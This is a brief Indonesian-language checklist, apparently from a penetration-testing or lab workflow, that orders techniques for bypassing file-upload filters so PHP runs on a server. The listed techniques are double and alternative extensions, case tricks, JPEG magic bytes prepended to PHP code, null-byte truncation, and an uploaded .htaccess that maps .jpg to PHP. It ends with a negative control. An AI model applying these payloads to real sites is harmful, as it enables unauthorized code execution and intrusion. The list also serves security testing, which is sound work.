# Urutan bypass

1. Ekstensi ganda: `b.php.jpg` + `;type=image/jpeg`
2. Huruf besar: `b.pHp`, `b.Phtml`
3. Ekstensi alternatif: `.php5`, `.phtml`, `.phar`
4. Magic bytes + ekstensi gambar (lawan `finfo`): `printf '\xff\xd8\xff<?php ...' > m.php.jpg`
5. Null byte (server lama): `b.php%00.jpg`
6. `.htaccess` sendiri: unggah `AddHandler application/x-httpd-php .jpg`
Kontrol negatif: `x.jpg` tanpa PHP → tampil sebagai gambar/teks, bukan eksekusi.
